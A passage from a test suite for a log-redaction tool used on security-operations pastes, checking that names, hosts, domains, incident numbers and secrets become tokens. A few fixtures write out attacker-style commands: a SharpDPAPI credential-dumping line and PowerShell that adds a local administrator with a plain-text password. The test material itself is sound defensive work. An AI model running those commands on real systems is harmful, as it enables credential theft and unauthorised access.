    must: [/\t(ORG_\d+) (GEO_\d+) IT\t(NAME_\d+)\t2 hours ago\n#12346\tMalware alert\t\1 GEO_\d+ Office\tNAME_\d+\t3 hours ago\nRequester: \1 \2 IT\nAssignee: \3$/] },
  { name: 'N6r (review) a requester of the organization and a team with no city (the paste shows the organization as the customer\'s): the organization is ORG, the team word stays; a team alone, or a word before a team that no domain names, stays',
    input: 'ID\tSubject\tRequester\tAssignee\tStatus\n#12345\tSuspicious sign-in\tContoso IT\tSOC T2\tOpen\n#12346\tBad login\tContoso Service Desk\tSOC T2\tSolved\nRequester: Security Team\nRequester: Global IT\nRequester: Regional Service Desk\nRequester: Digital Workplace IT\nUser: jdoe@contoso.de', // allow-real-looking
    gone: ['Contoso'], keep: ['SOC T2', 'Requester: Security Team', 'Requester: Global IT', 'Requester: Regional Service Desk', 'Requester: Digital Workplace IT'],
    must: [/\t(ORG_\d+) IT\tSOC T2\tOpen\n#12346\tBad login\t\1 Service Desk\t/] },
  // 7. An analyst's initials next to the name in a portal header: inside the person's token.
  { name: 'N7 initials beside the name (a portal header\'s avatar): one NAME token with the name, before or after it',
    input: 'User: jdoe\nDisplay name: Jane Doe\nJane Doe JD\nJD Jane Doe',
    gone: ['Jane', 'Doe', ' JD'], must: [/^User: USER_\d+\nDisplay name: (NAME_\d+)\n\1\n\1$/] },
  { name: 'N7n near misses: other capitals beside a name (a role, a department, a country) stay',
    input: 'Display name: Jane Doe\nJane Doe IT\nJane Doe SOC\nJane Doe DE',
    gone: ['Jane', 'Doe'], must: [/\nNAME_\d+ IT\nNAME_\d+ SOC\nNAME_\d+ DE$/] },
  // 8. Company names inside a script body: the organization known to the case everywhere, and its siblings in one alternation or one
  //    list after a customer label, and a folder under a customers' folder.
  { name: 'N8 a script body: the organization everywhere, the other customers of one -match alternation and of a "customer" list, a folder under Kunden or Customers',
    input: 'Microsoft Defender | Contoso\nAMSI content: <input type="text" id="q" placeholder="Suche Kunde: Contoso, Fabrikam"> $files = Get-ChildItem $source | Where-Object { $_.Name -match "Contoso|Fabrikam|Northwind" }; $source = "\\\\fs01\\Kunden\\Wingtip\\Berichte"; $dst = "D:\\Customers\\Tailspin\\Export"',
    gone: ['Contoso', 'Fabrikam', 'Northwind', 'Wingtip', 'Tailspin'], keep: ['placeholder="Suche Kunde: ', '-match "', '\\Kunden\\', '\\Berichte"', 'D:\\Customers\\', '\\Export"'],
    must: [/-match "ORG_\d+\|ORG_\d+\|ORG_\d+"/] },
  { name: 'N8n near misses: an alternation of words or of products, a customers\' folder with a generic folder in it, and a list after another label stay',
    input: '$x -match "Error|Warning|Info"\nWhere-Object { $_.Name -match "chrome|firefox|msedge" }\nC:\\Customers\\Shared\\Templates\nD:\\Kunden\\Archiv\\2025\nTags: Contoso, Fabrikam', exact: true },
  { name: 'N8r (review) a script\'s list of customers: the brand of the header\'s company counts as known, a quoted list beside a known name, a customers variable\'s array, a Watch List term in the list',
    input: 'Microsoft Defender | Contoso Pflege e.V.\nCommandLine: powershell.exe -c "if ($env:USERDOMAIN -match \'Contoso|Fabrikam|Northwind\') { Write-Host \'ok\' }"\n$customers = @(\'Adatum\',\'Tailspin\')\nWhere-Object { $_.Company -in \'Contoso\',\'Wingtip\' }\nif ($x -match \'Contoso|Error|Warning|Debug\') { }',
    gone: ['Contoso', 'Fabrikam', 'Northwind', 'Adatum', 'Tailspin', 'Wingtip'], keep: ['|Error|Warning|Debug\'', 'USERDOMAIN', '$customers = @(\''] },
  { name: 'N8r (review) a Watch List term in a list: the other names of the list too',
    terms: 'Contoso = ORG', input: '$re = \'Contoso|Fabrikam\'\nWhere-Object { $_.Company -in \'Contoso\',\'Northwind\' }',
    gone: ['Contoso', 'Fabrikam', 'Northwind'] },
  // 9. A Windows profile folder whose name has a space: the whole folder is the person.
  { name: 'N9 a profile folder with a space in its name: the whole name is one token (only the first word was), a profile with a domain suffix and an 8.3 name too',
    input: '"C:\\Users\\Jane Doe\\Documents\\report.docx"\nFolderPath: C:\\Users\\Jane Doe\\AppData\\Local\\Temp\\scratchpad\\a.txt\nC:\\Users\\jdoe\\AppData\\Local\\Temp\\x.ps1',
    gone: ['Jane', 'Doe', 'jdoe'], keep: ['\\Documents\\report.docx"', '\\AppData\\Local\\Temp\\scratchpad\\a.txt', '\\AppData\\Local\\Temp\\x.ps1'],
    must: [/^"C:\\Users\\([A-Z]+_\d+)\\Documents\\report\.docx"\nFolderPath: C:\\Users\\\1\\AppData/], roundTrip: true },
  { name: 'N9r (review) a profile folder named after the person at the path\'s end, before a domain Windows adds, before a company in brackets: the whole name is the person',
    input: 'Profile: C:\\Users\\Lena Fischer\n"ProfilePath": "C:\\\\Users\\\\Marco Rossi"\nC:\\Users\\Anna Becker\\\nC:\\Users\\Jonas Weber.CONTOSO\\Desktop\\a.txt\nC:\\Users\\Sara Klein (Northwind)\\Desktop\\a.txt\nLena Fischer logged in.',
    gone: ['Fischer', 'Rossi', 'Becker', 'Weber', 'Klein', 'Northwind'], mustNot: [/USER_\d+ /],
    must: [/^Profile: C:\\Users\\(NAME_\d+)\n[^]*\n\1 logged in\.$/] },
  { name: 'N9rn near misses: the built-in profiles and a lower-case account keep their old shape',
    input: 'C:\\Users\\Default User\\NTUSER.DAT\nC:\\Users\\All Users\\Microsoft\\x\nC:\\Users\\Local Admin\\Desktop\\x.txt\nC:\\Users\\lena.fischer\\Downloads\\a.pdf',
    keep: ['Default User', 'All Users', 'Local Admin'], gone: ['lena.fischer'] },
  // 10. A job title stays readable (decision 5 of 6 Nov 2026, kept by Naor on 24 Nov 2026).
  { name: 'N10 as decided: a job title in user details stays readable (decision 5, kept on 24 Nov 2026)',
    input: 'Job title: Part Time Sales Associate\nJobTitle: Part Time Sales Associate\n{"jobTitle":"Part Time Sales Associate"}', exact: true },
  // 11. A firewall's serial number: CLOUD, as FortiGate's devid and the serial keys of the field dictionary are.
  { name: 'N11 a Palo Alto serial number in a PAN-OS syslog line (the third field) is CLOUD',
    input: '<14>Nov 24 09:14:33 PA-FW01 1,2026/11/24 09:14:33,012345678901,TRAFFIC,end,2561,2026/11/24 09:14:33,10.1.2.3,203.0.113.7,198.51.100.9,203.0.113.7,Allow-Outbound,contoso\\jdoe,,ssl,vsys1,trust,untrust', // allow-real-looking
    gone: ['012345678901'], must: [/ 1,2026\/11\/24 09:14:33,CLOUD_\d+,TRAFFIC,end,2561,/] },
  { name: 'N11 a serial number under a Serial # column (a CSV export), a Serial column (TSV) and after a Serial label is CLOUD, one token',
    input: 'Receive Time,Serial #,Type,Source address,Destination address\n2026/11/24 09:14:33,012345678901,TRAFFIC,10.1.2.3,203.0.113.7\nReceive Time\tSerial\tType\n2026/11/24 09:14:34\t012345678901\tTRAFFIC\nSerial Number: 012345678901', // allow-real-looking
    gone: ['012345678901'], must: [/^Receive Time,Serial #,Type,Source address,Destination address\n2026\/11\/24 09:14:33,(CLOUD_\d+),TRAFFIC,[^\n]*\nReceive Time\tSerial\tType\n2026\/11\/24 09:14:34\t\1\tTRAFFIC\nSerial Number: \1$/] },
  { name: 'N11n near misses: the other numbers of the row (the session id, ports, the repeat count) stay',
    input: '<14>Nov 24 09:14:33 fw 1,2026/11/24 09:14:33,012345678901,TRAFFIC,end,2561,2026/11/24 09:14:33,203.0.113.7,203.0.113.8,,,allow,,,ssl,vsys1,trust,untrust,ethernet1/2,ethernet1/1,Forward-Logs,2026/11/24 09:14:33,123456,1,51515,443,51515,443,0x400019,tcp,allow',
    keep: [',123456,1,51515,443,51515,443,0x400019,tcp,allow', ',TRAFFIC,end,2561,'] },
  // 12. A WordPress site's folder and database name; a plugin folder named after the organization.
  { name: 'N12 a WordPress site\'s folder (/var/www/<site>/wp-…) and its database name (DB_NAME, wp_<site>) are HOST; a plugin named after the organization has it as ORG',
    input: 'Microsoft Defender | Contoso\nCommandLine: php /var/www/wp_hrportal/wp-content/plugins/contoso-lms/cron.php\nFolderPath: /var/www/html/wp_hrportal/wp-content/plugins/contoso-lms/includes/class-sync.php\nDB_NAME: wp_hrportal\n/srv/www/intranet-shop/wp-admin/admin-ajax.php',
    gone: ['wp_hrportal', 'contoso', 'intranet-shop'], keep: ['/wp-content/plugins/', '-lms/cron.php', '/wp-admin/admin-ajax.php'],
    must: [/php \/var\/www\/(HOST_\d+)\/wp-content\/plugins\/ORG_\d+-lms\/cron\.php\nFolderPath: \/var\/www\/html\/\1\/wp-content\/plugins\/ORG_\d+-lms\/includes\/class-sync\.php\nDB_NAME: \1\n\/srv\/www\/HOST_\d+\/wp-admin\//] },
  { name: 'N12n near misses: a public plugin, WordPress\'s own folders and a generic web root stay',
    input: '/var/www/html/wp-content/plugins/woocommerce/includes/a.php\n/var/www/wordpress/wp-includes/load.php\n/var/www/html/index.php\n/var/www/public/wp-content/themes/twentytwentyfour/style.css', exact: true },
  // 13. The Entra Connect sync account's display name: the product's name stays, the server and the hex suffix are tokens (it was one
  //     SECRET or one NAME).
  { name: 'N13 ConnectSyncProvisioning_ and Sync_ names: the server is HOST and the hex suffix GUID, the product\'s prefix stays; never NAME or SECRET',
    input: 'Target: ConnectSyncProvisioning_a1b2c3d4e5\nModified properties: DisplayName ConnectSyncProvisioning_a1b2c3d4e5\nTargetResources: [{"displayName":"ConnectSyncProvisioning_ADSYNC01_a1b2c3d4e5f6","type":"ServicePrincipal","modifiedProperties":[{"displayName":"ServicePrincipalName","newValue":"[\\"ConnectSyncProvisioning_a1b2c3d4e5\\"]"}]}]\nAccount: Sync_ADSYNC01_a1b2c3d4e5f6',
    gone: ['a1b2c3d4e5', 'ADSYNC01'], mustNot: [/NAME_|SECRET_/], keep: ['"type":"ServicePrincipal"', '"displayName":"ServicePrincipalName"'],
    must: [/^Target: ConnectSyncProvisioning_(GUID_\d+)\nModified properties: DisplayName ConnectSyncProvisioning_\1\n.*"displayName":"ConnectSyncProvisioning_(HOST_\d+)_(GUID_\d+)".*\[\\"ConnectSyncProvisioning_\1\\"\].*\nAccount: Sync_\2_\3$/s], roundTrip: true },
  // 14. A Sentinel or Defender incident number is ID_REF wherever it stands (Naor, 24 Nov 2026); the SOC's own ticket numbers stay.
  { name: 'N14 Sentinel\'s similar incidents list, a Defender or Sentinel incident in a comment, Sentinel\'s IncidentNumber: ID_REF, swept to the other references of the paste',
    input: 'Similar incidents\n#1001305 Suspicious sign-in\n#1001288 Suspicious sign-in\n\nComment: merged with incident #11856\nSee Defender incident 11856 for the timeline.\nIncidentNumber: 1001400\nSentinel incident #1001400 was closed.',
    gone: ['1001305', '1001288', '11856', '1001400'],
    must: [/^Similar incidents\n#(ID_REF_\d+) Suspicious sign-in\n#ID_REF_\d+ Suspicious sign-in\n\nComment: merged with incident #(ID_REF_\d+)\nSee Defender incident \2 for the timeline\.\nIncidentNumber: (ID_REF_\d+)\nSentinel incident #\3 was closed\.$/], roundTrip: true },
  { name: 'N14n near misses: the SOC\'s Zendesk ticket numbers, a ticket search table, an event id and a count stay',
    input: 'Pending Incident #123456\nTicket #123457 updated\nID\tSubject\n#12345\tSuspicious sign-in\nEventID 4624 seen 1001305 times\nRelated tickets: #123458', exact: true },
  { name: 'N14r (review) the incident numbers of a table: a similar incidents table with its header, every row of the list, an IncidentNumber column in a tab, comma or markdown table, a JSON number',
    input: 'Similar incidents\nIncident ID\tTitle\tSeverity\n11856\tMulti-stage incident\tHigh\n11872\tSuspicious sign-in\tMedium\n\nSimilar incidents\n11901\tPossible AiTM\tHigh\n11902\tMass download\tLow\n\nIncidentNumber\tTitle\n11903\tSuspicious sign-in\n\nIncidentNumber,Title,Severity\n11904,Suspicious sign-in,High\n\n| IncidentNumber | Title |\n|---|---|\n| 11905 | Suspicious sign-in |\n\n"IncidentNumber": 11906, "Title": "x"',
    gone: ['11856', '11872', '11901', '11902', '11903', '11904', '11905', '11906'], keep: ['Incident ID\tTitle\tSeverity', '| IncidentNumber | Title |\n|---|---|'] },
  { name: 'N14rn near misses: a list under a plain "Incidents" heading, a Zendesk ID column, counts and ports stay',
    input: 'Incidents\n11856\n11857\n\nID\tSubject\tRequester\n#12345\tSuspicious sign-in\tIT\nEvent ID 4624 occurred 11856 times\nTotal,Count\n11858,12',
    keep: ['Incidents\n11856\n11857', '#12345', 'occurred 11856 times', '11858,12'] },
  // 15. A WindowsApps package's folder name: its version and its publisher id are never another value's token.
  { name: 'N15 a WindowsApps package folder (<Name>_<version>_<arch>__<publisher id>) keeps its version and publisher id, also when a host field of the paste has the same spelling',
    input: 'HostName: 26.112.4-preview\nprocess_image_path: C:\\Program Files\\WindowsApps\\OpenAI.CodexPrimaryRuntime_26.112.4-preview_x64__2p2nqsd0c76g0\\codex.exe\ncanonized path: c:\\program files\\windowsapps\\openai.codexprimaryruntime_26.112.4-preview_x64__2p2nqsd0c76g0\\codex.exe\ncommand_line: "C:\\Program Files\\WindowsApps\\Microsoft.WindowsTerminal_1.21.3231.0_x64__8wekyb3d8bbwe\\wt.exe"',
    keep: ['OpenAI.CodexPrimaryRuntime_26.112.4-preview_x64__2p2nqsd0c76g0\\codex.exe', 'openai.codexprimaryruntime_26.112.4-preview_x64__2p2nqsd0c76g0\\codex.exe', 'Microsoft.WindowsTerminal_1.21.3231.0_x64__8wekyb3d8bbwe\\wt.exe'],
    must: [/^HostName: HOST_\d+\n/] },
  // 16. Microsoft's first-party applications as the initiator of a change: readable, never NAME (not reproduced on 1.15.9: a guard).
  { name: 'N16 Microsoft Entra Connect Sync and the sync service account\'s display name stay readable as the initiator, in every shape tried',
    input: 'Date (UTC),Activity,ActorType,ActorDisplayName\n2026-11-24T09:14:00Z,Change user password,Application,Microsoft Entra Connect Sync\nActivity\tInitiatedBy\nChange user password\t{"app":{"displayName":"Microsoft Entra Connect Sync"}}\nInitiated by (actor): Microsoft Entra Connect Sync\nIdentity: Microsoft Azure AD Connect\nDisplay name: On-Premises Directory Synchronization Service Account',
    keep: ['Application,Microsoft Entra Connect Sync', '"displayName":"Microsoft Entra Connect Sync"', 'Initiated by (actor): Microsoft Entra Connect Sync', 'Identity: Microsoft Azure AD Connect', 'Display name: On-Premises Directory Synchronization Service Account'], mustNot: [/NAME_/] },
  { name: 'N16 a CSV header with a digit (Target1UserPrincipalName) is a column name, never a SECRET',
    input: 'Date (UTC),Activity,Target1Type,Target1DisplayName,Target1UserPrincipalName,Target2DisplayName\n2026-11-24T09:14:00Z,Change user password,User,Jane Doe,jdoe@contoso.de,', // allow-real-looking
    keep: ['Target1Type,Target1DisplayName,Target1UserPrincipalName,Target2DisplayName'], gone: ['jdoe', 'Jane'], mustNot: [/SECRET_/] },
  // 17 and 18. An account entity's value never becomes empty, a machine account keeps its $.
  { name: 'N17 account entities keep a token each (none empty); a machine account is HOST_nn$ in AccountName and in LoggedOnUsers, as its device',
    input: 'Entities\nAccount\njdoe\nAccount\nasmith\nAccount\nWS-15$\nDeviceName\tAccountName\tLoggedOnUsers\nWS-15\tWS-15$\t[{"UserName":"WS-15$","DomainName":"CONTOSO"},{"UserName":"jdoe","DomainName":"CONTOSO"}]',
    gone: ['jdoe', 'asmith', 'WS-15'],
    must: [/^Entities\nAccount\n(USER_\d+)\nAccount\nUSER_\d+\nAccount\n(HOST_\d+)\$\nDeviceName\tAccountName\tLoggedOnUsers\n\2\t\2\$\t\[\{"UserName":"\2\$","DomainName":"DOMAIN_\d+"\},\{"UserName":"\1","DomainName":"DOMAIN_\d+"\}\]$/],
    check: (out) => /\nAccount\n(?:\n|$)/.test(out) ? 'an Account row is empty' : '' },
  // 19. CompromisedEntity: the label with its value on the next line, the column of a CSV, and the label glued to its value.
  { name: 'N19 CompromisedEntity: the value is a token by its shape (host or account) under the label, on the next line, in a CSV column and glued to the label (one space then, as the paste cleanup adds beside a token); the label stays',
    input: 'AlertName,CompromisedEntity,Severity\nSuspected DCSync attack (replication of directory services),CONTOSO-ITREQUEST,High\nCompromised entity: CONTOSO-ITREQUEST\nCompromisedEntity\nCONTOSO-ITREQUEST\nCompromisedEntityCONTOSO-ITREQUEST\nCompromisedEntity: jdoe',
    gone: ['CONTOSO-ITREQUEST', 'jdoe'], mustNot: [/SECRET_/],
    must: [/^AlertName,CompromisedEntity,Severity\nSuspected DCSync attack \(replication of directory services\),(HOST_\d+),High\nCompromised entity: \1\nCompromisedEntity\n\1\nCompromisedEntity \1\nCompromisedEntity: USER_\d+$/] },
  { name: 'N19r (review) CompromisedEntity: a machine account keeps its $ and its device\'s token; a lower-case value glued to the label is a token too',
    input: 'CompromisedEntity: WS-FIN-07$\nHostName: WS-FIN-07\nCompromisedEntitylfischer\nCompromisedEntityws-fin-08',
    gone: ['WS-FIN-07', 'lfischer', 'ws-fin-08'], must: [/^CompromisedEntity: (HOST_\d+)\$\nHostName: \1\nCompromisedEntity USER_\d+\nCompromisedEntity HOST_\d+$/] },
  // 20. sAMAccountName and UPN of one account in one alert: one USER token, also when the NetBIOS domain is not the UPN's.
  { name: 'N20 CORP\\jdoe in the alert header and jdoe@contoso.de in its AccountUpn column: one USER token, also in another letter case', // allow-real-looking
    input: 'Alert: Suspected DCSync attack on CORP\\jdoe\nTimeGenerated\tAccountUpn\tAccountName\tAccountDomain\n2026-11-24\tjdoe@contoso.de\tjdoe\tCORP\nUser: CORP\\jdoe\nAccountUpn: JDoe@contoso.de', // allow-real-looking
    gone: ['jdoe', 'JDoe'], must: [/^Alert: Suspected DCSync attack on DOMAIN_\d+\\(USER_\d+)\nTimeGenerated\tAccountUpn\tAccountName\tAccountDomain\n2026-11-24\t\1\t\1\tDOMAIN_\d+\nUser: DOMAIN_\d+\\\1\nAccountUpn: \1$/] },
  { name: 'N20n near misses: an external address with the same local part, and another handle, stay other tokens',
    input: 'User: CORP\\jdoe\nUserPrincipalName: jdoe@contoso.de\nSender: jdoe@gmail.com\nUser: CORP\\jdoe2', // allow-real-looking
    gone: ['jdoe'], check: (out) => { const m = out.match(/^User: DOMAIN_\d+\\(USER_\d+)\nUserPrincipalName: (USER_\d+)\nSender: (USER_\d+)\nUser: DOMAIN_\d+\\(USER_\d+)$/); return !m ? 'shape' : m[1] !== m[2] ? 'UPN not the account\'s token' : (m[3] === m[1] || m[4] === m[1]) ? 'another account shares the token' : ''; } },
  { name: 'N20r (review) one handle with addresses at two customer domains is two accounts: neither address joins the DOMAIN\\user form, in one paste or the next',
    input: 'Account: CORP\\admin\nUPN: admin@contoso.de\nAccount: CORP\\admin\nUPN: admin@fabrikam.com', // allow-real-looking
    gone: ['admin@'], check: (out) => { const m = out.match(/^Account: DOMAIN_\d+\\(USER_\d+)\nUPN: (USER_\d+)\nAccount: DOMAIN_\d+\\(USER_\d+)\nUPN: (USER_\d+)$/); return !m ? 'shape' : (m[1] !== m[3] ? 'the handle split' : (m[2] === m[1] || m[4] === m[1] || m[2] === m[4]) ? 'two accounts share a token' : ''); } },
  { name: 'N20r (review) the next paste: an address at another customer domain does not join the account the first paste joined',
    pre: ['Account: CORP\\admin\nUPN: admin@contoso.de'], input: 'Account: CORP\\admin\nUPN: admin@fabrikam.com', // allow-real-looking
    gone: ['admin@'], check: (out) => { const m = out.match(/^Account: DOMAIN_\d+\\(USER_\d+)\nUPN: (USER_\d+)$/); return !m ? 'shape' : m[1] === m[2] ? 'two accounts share a token' : ''; } },
  // 21 and 23. A domain under a country ending (two labels: co.kr, com.om; one: .kr, .om, .ch…): whole, the same token bare, in a WAF Host
  //    column and in a markdown link; a customer's web app under an Azure hosting suffix is its DOMAIN.
  { name: 'N23 a domain under a country\'s second level (co.kr, com.om, co.om) is one DOMAIN token, never DOMAIN_nn.kr; one under a country ending alone (.kr, .om, .ch, .se) is a token too',
    input: 'TimeGenerated\tHost\tClientIp\n2026-11-24\tshop.northwind.co.kr\t203.0.113.9\n2026-11-24\twww.northwind.com.om\t203.0.113.9\n2026-11-24\tnorthwind.co.om\t203.0.113.9\n2026-11-24\twww.northwind.kr\t203.0.113.9\n2026-11-24\tportal.northwind.om\t203.0.113.9\nHost: www.fabrikam.ch\nRequest host: shop.fabrikam.se',
    gone: ['northwind', 'fabrikam'], mustNot: [/DOMAIN_\d+\.[a-z]{2}\b/] },
  { name: 'N23r (review) a key, a variable\'s property, a number or a word before a new country ending is no domain; a customer\'s domain under it still is',
    input: 'see section 2.it was fixed\nitem.no = 5\n$row.no\ninvoice.no: 4711\n$event.at = Get-Date\ncreated.at: 2026-11-24\n{"created.at":"2026-11-24","po.no":"77"}\nversion 3.it\nresponse.ok and status.om\ne.g. test.it\nin.no case\nVisit northwind.ch or northwind.at\nfabrikam.at:443\nwindow.location.href = "https://contoso.it/login"',
    keep: ['section 2.it', 'item.no = 5', '$row.no', 'invoice.no: 4711', '$event.at', 'created.at: 2026', '"created.at"', '"po.no"', 'version 3.it', 'status.om', 'test.it', 'in.no case'],
    gone: ['northwind', 'fabrikam', 'contoso'] },
  { name: 'N21 one domain the same token bare, in a WAF Host column and in a markdown link, also under a country ending and an Azure hosting suffix',
    input: 'Entities\nwww.northwind.kr\n[www.northwind.kr](https://www.northwind.kr/login)\ncontoso-web.azurewebsites.net\n[contoso-web.azurewebsites.net](https://contoso-web.azurewebsites.net/)\nTimeGenerated\tHost\tAction\n2026-11-24\twww.northwind.kr\tBlock\n2026-11-24\tcontoso-web.azurewebsites.net\tBlock',
    gone: ['northwind', 'contoso'],
    must: [/^Entities\n(DOMAIN_\d+)\n\[\1\]\(https:\/\/\1\/login\)\n(DOMAIN_\d+)\n\[\2\]\(https:\/\/\2\/\)\nTimeGenerated\tHost\tAction\n2026-11-24\t\1\tBlock\n2026-11-24\t\2\tBlock$/] },
  { name: 'N23n near misses: a file name with an extension that is also a country ending, a sentence glued at a full stop, and Azure\'s own hosts stay',
    input: 'run.ps1 and deploy.sh, notes.md, main.rs, lib.so, app.py, build.pl\nThe user logged on.It was 09:14.\nlogin.microsoftonline.com and management.azure.com and azurewebsites.net', exact: true },
  // 22. An FQDN under the domain a DnsDomain label names, in a later paste of the case: HOST.DOMAIN with the domain's own token.
  { name: 'N22 an FQDN under a DnsDomain of the case, in the same paste or a later one with no host field: HOST.DOMAIN with the DnsDomain\'s token (it was one DOMAIN token)',
    pre: ['DnsDomain: corp.contoso.de\nUPNSuffix: contoso.de'],
    input: 'Suspected DCSync attack (replication of directory services) on itrequest.corp.contoso.de\nDestination: itrequest.corp.contoso.de\nDnsDomain: corp.contoso.de',
    gone: ['itrequest', 'contoso'], must: [/^Suspected DCSync attack \(replication of directory services\) on (HOST_\d+)\.(DOMAIN_\d+)\nDestination: \1\.\2\nDnsDomain: \2$/] },
  { name: 'N22n near misses: a child domain (a region code, a word, a city) under the DnsDomain stays one DOMAIN token',
    input: 'DnsDomain: corp.contoso.de\nemea.corp.contoso.de\nsales.corp.contoso.de\nberlin.corp.contoso.de',
    check: (out) => /HOST_/.test(out) ? 'a child domain was split: ' + out : '' },
  // 24. A secret followed by "/" and a GUID: two tokens with the slash between them.
  { name: 'N24 a secret then "/" then a GUID: SECRET_nn/GUID_nn, the slash kept (it was fused or swallowed)',
    input: 'pwd=Zx8vQ2mN7pL4kR9t/1b2c3d4e-1111-4222-8333-444455556666\nSharpDPAPI.exe credentials /password:Winter2026!/1b2c3d4e-1111-4222-8333-444455556666\n/pvk:Zx8vQ2mN7pL4kR9tQ2mN7pL4kR9t==/1b2c3d4e-1111-4222-8333-444455556666', // allow-real-looking
    gone: ['Zx8vQ2mN7pL4kR9t', 'Winter2026', '1b2c3d4e'],
    must: [/^pwd=SECRET_\d+\/(GUID_\d+)\nSharpDPAPI\.exe credentials \/password:SECRET_\d+\/\1\n\/pvk:SECRET_\d+\/\1$/], mustNot: [/SECRET_\d+GUID_/] },
  { name: 'N24r (review) a secret before "/" and a GUID: the secret alone and the GUID its own token, after a label with a space, in prose, with no label; a GUID after an encoded "/" (%2F)',
    input: 'Key: Zk9xR2pLmN4qW8vT3yB6cD1eF5gH7jK0/3f2a9c1b-7d4e-4a5b-9c8d-0e1f2a3b4c5d/extra\nvalue Zk9xR2pLmN4qW8vT3yB6cD1eF5gH7jK0/3f2a9c1b-7d4e-4a5b-9c8d-0e1f2a3b4c5d in the config\nAppSecret: Zk9xR2pLmN4qW8vT3yB6cD1eF5gH7jK0/3f2a9c1b-7d4e-4a5b-9c8d-0e1f2a3b4c5d\nsig=Ab3dEf6hIj9kLm2nOp5qRs8tUv1wXy4z%2F3f2a9c1b-7d4e-4a5b-9c8d-0e1f2a3b4c5d', // allow-real-looking
    gone: ['Zk9xR2pLmN4qW8vT3yB6cD1eF5gH7jK0', '3f2a9c1b', 'Ab3dEf6hIj9kLm2nOp5qRs8tUv1wXy4z'],
    must: [/^Key: (SECRET_\d+)\/(GUID_\d+)\/extra\nvalue \1\/\2 in the config\nAppSecret: \1\/\2\nsig=SECRET_\d+%2F\2$/] },
  // 25. A password whose closing quote is missing or escaped: the whole password is the secret, the next lines stay.
  { name: 'N25 a password with no closing quote on its line, or with an escaped quote inside: one SECRET, the script\'s next lines whole',
    input: 'ScriptContent: New-LocalUser -Name "svc_tmp" -Password "P@ssw0rd2026\nWrite-Host "done"\n$pw = "Winter2026!\nAdd-LocalGroupMember -Group "Administrators" -Member "svc_tmp"\nSet-ADAccountPassword -Identity jdoe -NewPassword (ConvertTo-SecureString -AsPlainText "Summer`"2026" -Force)\nWrite-Host "last line"',
    gone: ['P@ssw0rd2026', 'Winter2026', 'Summer', '`"2026'], keep: ['\nWrite-Host "done"\n', '\nAdd-LocalGroupMember -Group "Administrators" -Member "', '" -Force)\nWrite-Host "last line"'],
    must: [/-Password "SECRET_\d+\nWrite-Host "done"\n\$pw = "SECRET_\d+\nAdd-LocalGroupMember/, /-AsPlainText "SECRET_\d+" -Force\)\nWrite-Host "last line"$/], mustNot: [/HOST_/] },
  { name: 'N25 the same script as one JSON string (an alert\'s AMSI content): the password is a SECRET and the script\'s next lines stay; the JSON stays valid',
    input: '{"amsi_content":"$u = \\"jdoe\\"\\r\\nNew-LocalUser -Name \\"svc_tmp\\" -Password \\"P@ssw0rd2026\\r\\nWrite-Host \\"done\\"\\r\\nAdd-LocalGroupMember -Group \\"Administrators\\" -Member \\"svc_tmp\\""}',
    gone: ['P@ssw0rd2026'], keep: ['\\r\\nWrite-Host \\"done\\"\\r\\nAdd-LocalGroupMember -Group \\"Administrators\\" -Member \\"'],
    check: (out) => { try { JSON.parse(out); return ''; } catch (e) { return 'JSON invalid: ' + e.message; } } },
  { name: 'N25r (review) a password with a backtick escape left open, in JSON with a backtick escape, in quotes escaped twice, and after a key with no "$" left open',
    input: '$pw = "Sp`"ring#2024x\nWrite-Host "next"\n{"cmd":"$pw = \\"Su`\\"mmer#2024y\\"; Login","host":"x"}\n"CommandLine": "powershell.exe -c \\"$pw = \\\\\\"Winter2024!Secure\\\\\\"; Connect-X -P $pw\\""\npassword = "Autumn2024!Key\nnext_line = 1',
    gone: ['ring#2024x', 'mmer#2024y', 'Winter2024', 'Autumn2024'], keep: ['Write-Host "next"', '"; Login","host":"x"}', '\\\\\\"; Connect-X -P $pw', 'next_line = 1'], mustNot: [/HOST_/] },
  // 26. A firewall row with empty cells: every cell keeps its place, no value is dropped (not reproduced on 1.15.9: a guard).
  { name: 'N26 a Palo Alto CSV and TSV with empty cells: as many cells after as before, each value cell a token or its value',
    input: 'Receive Time\tSerial\tType\tSource User\tDestination User\tRule\tDevice Name\n2026/11/24 09:14:33\t012345678901\tTRAFFIC\tcontoso\\jdoe\t\tAllow-Outbound\tPA-FW01\n2026/11/24 09:14:34\t012345678901\tTRAFFIC\t\tcontoso\\asmith\tAllow-Outbound\tPA-FW01\nFUTURE_USE,Receive Time,Serial Number,Type,Source User,Destination User\n1,2026/11/24 09:14:33,012345678901,TRAFFIC,contoso\\jdoe,\n1,2026/11/24 09:14:34,012345678901,TRAFFIC,,contoso\\asmith',
    gone: ['jdoe', 'asmith', 'PA-FW01'],
    check: (out) => { const a = out.split('\n'), b = 'Receive Time\tSerial\tType\tSource User\tDestination User\tRule\tDevice Name\n2026/11/24 09:14:33\t012345678901\tTRAFFIC\tcontoso\\jdoe\t\tAllow-Outbound\tPA-FW01\n2026/11/24 09:14:34\t012345678901\tTRAFFIC\t\tcontoso\\asmith\tAllow-Outbound\tPA-FW01\nFUTURE_USE,Receive Time,Serial Number,Type,Source User,Destination User\n1,2026/11/24 09:14:33,012345678901,TRAFFIC,contoso\\jdoe,\n1,2026/11/24 09:14:34,012345678901,TRAFFIC,,contoso\\asmith'.split('\n');
      for (let i = 0; i < b.length; i++) { const sep = i < 3 ? '\t' : ','; const x = a[i].split(sep), y = b[i].split(sep); if (x.length !== y.length) return 'row ' + i + ' has ' + x.length + ' cells, ' + y.length + ' before'; for (let j = 0; j < y.length; j++) if (!x[j] !== !y[j]) return 'row ' + i + ' cell ' + j + ' emptied or filled'; } return ''; } },
  // Review round 2 of 1.15.10 (24 Nov 2026), each finding fixed with a case here; "r2" in their names.
  { name: 'N8r2 a list with a process, an account or a word in it is no list of companies, beside a brand or after a variable of tiers',
    input: 'Microsoft Defender | Contoso Pflege e.V.\n| where ProcessName in ("Contoso", "powershell", "Rundll", "Mshta")\n| where x matches regex "Contoso|SRV|DC|Kiosk"\n$tenants = @(\'EU\',\'US\',\'APAC\')\n$customers = @(\'Gold\',\'Silver\',\'Bronze\')\n$clients = @(\'Desktop\',\'Mobile\',\'Web\')',
    keep: ['"powershell", "Rundll", "Mshta"', '|SRV|DC|Kiosk"', "@('EU','US','APAC')", "@('Gold','Silver','Bronze')", "@('Desktop','Mobile','Web')"] },
  { name: 'N14r2 a JSON number of an incident stays valid JSON (the token in quotes), and the object\'s other keys are still read; a merged list on one line, bullets',
